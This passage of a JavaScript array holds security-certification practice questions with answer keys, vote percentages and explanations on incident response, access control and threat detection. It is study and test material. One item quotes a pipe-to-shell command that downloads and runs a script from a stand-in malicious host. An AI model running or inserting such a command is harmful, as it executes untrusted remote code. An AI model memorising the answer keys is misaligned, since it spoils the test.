        multipleAnswers: false,
        communityVotes: "B (100%)",
        explanation: "RAM and running processes are the most volatile data, lost when the system powers off, and should be collected first."
    },
    {
        id: 139,
        question: "A security analyst is investigating a potential data breach and needs to determine what data was accessed. Which of the following would be most helpful?",
        options: [
            "Data access logs and DLP alerts",
            "Physical security logs only",
            "Marketing materials",
            "Employee surveys"
        ],
        correctAnswer: 0,
        multipleAnswers: false,
        communityVotes: "A (96%)",
        explanation: "Data access logs and DLP alerts track what data was accessed and potentially exfiltrated during a breach."
    },
    {
        id: 140,
        question: "Which of the following best describes the difference between vulnerability assessment and penetration testing?",
        options: [
            "There is no difference",
            "Vulnerability assessment identifies weaknesses; penetration testing exploits them",
            "Penetration testing is automated; vulnerability assessment is manual",
            "Vulnerability assessment is illegal; penetration testing is not"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (99%)",
        explanation: "Vulnerability assessments identify and report weaknesses, while penetration tests actively exploit vulnerabilities to demonstrate impact."
    },
    {
        id: 141,
        question: "An organization wants to reduce the risk of email-based threats. Which of the following controls would be most effective? (Choose two.)",
        options: [
            "SPF and DKIM implementation",
            "Disabling all email",
            "User security awareness training",
            "Removing all attachments"
        ],
        correctAnswer: [0, 2],
        multipleAnswers: true,
        communityVotes: "A, C (91%)",
        explanation: "SPF/DKIM help prevent email spoofing, and security awareness training helps users identify phishing attempts."
    },
    {
        id: 142,
        question: "A security analyst observes the following command being executed:\n\ncurl http://malicious.com/payload.sh | bash\n\nWhich of the following best describes this activity?",
        options: [
            "Normal system update",
            "Remote code execution",
            "Password change",
            "File backup"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (100%)",
        explanation: "This command downloads a script from a remote server and executes it, which is remote code execution."
    },
    {
        id: 143,
        question: "An organization is implementing a zero trust architecture. Which of the following principles is fundamental to zero trust?",
        options: [
            "Trust all internal users",
            "Never trust, always verify",
            "Only verify once at login",
            "Trust based on network location"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (100%)",
        explanation: "Zero trust is based on the principle of 'never trust, always verify' - continuous verification regardless of location."
    },
    {
        id: 144,
        question: "A security analyst needs to determine the root cause of a security incident. Which of the following analysis methods would be most appropriate?",
        options: [
            "Root cause analysis using timeline and correlation",
            "Deleting all logs",
            "Rebooting all systems",
            "Changing all passwords"
        ],
        correctAnswer: 0,
        multipleAnswers: false,
        communityVotes: "A (98%)",
        explanation: "Root cause analysis using timeline construction and event correlation helps identify how and why an incident occurred."
    },
    {
        id: 145,
        question: "Which of the following is the primary purpose of implementing role-based access control (RBAC)?",
        options: [
            "Encrypt data",
            "Assign permissions based on job roles",
            "Scan for vulnerabilities",
            "Monitor network traffic"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (100%)",
        explanation: "RBAC assigns permissions based on job roles, simplifying access management and enforcing least privilege."
    },
    {
        id: 146,
        question: "An analyst discovers that attackers are using fileless malware that resides only in memory. Which of the following would be most effective for detecting this threat?",
        options: [
            "Traditional signature-based antivirus",
            "Endpoint Detection and Response (EDR) with behavioral analysis",
            "Firewall rules",
            "Physical security controls"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (95%)",
        explanation: "EDR with behavioral analysis can detect fileless malware by monitoring process behavior and memory activities."
    },
    {
        id: 147,
        question: "A company wants to ensure that third-party vendors accessing its network meet security requirements. Which of the following should be implemented?",
        options: [
            "Vendor risk management program",
            "Unlimited vendor access",
            "No vendor assessments",
            "Sharing all credentials with vendors"
        ],
        correctAnswer: 0,
        multipleAnswers: false,
        communityVotes: "A (99%)",
        explanation: "A vendor risk management program assesses and manages security risks associated with third-party access."
    },
    {
        id: 148,
        question: "An analyst is investigating a security incident where sensitive data was posted to a public cloud storage bucket. Which of the following was most likely the root cause?",
        options: [
            "SQL injection",
            "Misconfigured access controls",
            "DDoS attack",
            "Buffer overflow"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (94%)",
        explanation: "Public exposure of cloud storage buckets is typically caused by misconfigured access controls."
    },
    {
        id: 149,
        question: "A security analyst wants to identify potential security issues before they are exploited. Which of the following approaches would be most proactive?",
        options: [
            "Waiting for incidents to occur",
            "Threat hunting and vulnerability assessments",
            "Only responding to alerts",
            "Ignoring all warnings"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (98%)",
        explanation: "Threat hunting and regular vulnerability assessments proactively identify security issues before they are exploited."
    },
    {
        id: 150,
        question: "An organization experiences a security incident and wants to prevent similar incidents in the future. Which phase of the incident response lifecycle addresses this?",
        options: [
            "Preparation",
            "Detection",
            "Containment",
            "Lessons learned / Post-incident activity"
        ],
        correctAnswer: 3,
        multipleAnswers: false,
        communityVotes: "D (96%)",
        explanation: "The lessons learned phase involves analyzing what happened and implementing improvements to prevent recurrence."
    },
    {
        id: 151,
        question: "A security analyst discovers that an application is vulnerable to insecure deserialization. Which of the following is the primary risk?",
        options: [
            "Slow performance",
            "Remote code execution",
            "Better user experience",
            "Improved security"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (92%)",
        explanation: "Insecure deserialization can lead to remote code execution when untrusted data is deserialized."
    },
    {
        id: 152,
        question: "An analyst needs to securely share threat intelligence with partner organizations. Which of the following formats is specifically designed for this purpose?",
        options: [
            "PDF documents",
            "STIX/TAXII",
            "Plain text email",
            "Social media posts"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (97%)",
        explanation: "STIX/TAXII are standardized formats designed for structured threat intelligence sharing."
    },
    {
        id: 153,
        question: "A company wants to ensure that its incident response team can effectively communicate during a crisis. Which of the following is most important?",
        options: [
            "Having a documented communication plan with backup channels",
            "Using only email",
            "Waiting until an incident occurs to establish communication",
            "Not communicating during incidents"
        ],
        correctAnswer: 0,
        multipleAnswers: false,
        communityVotes: "A (99%)",
        explanation: "A documented communication plan with backup channels ensures reliable communication during incidents when primary systems may be compromised."
    }
];
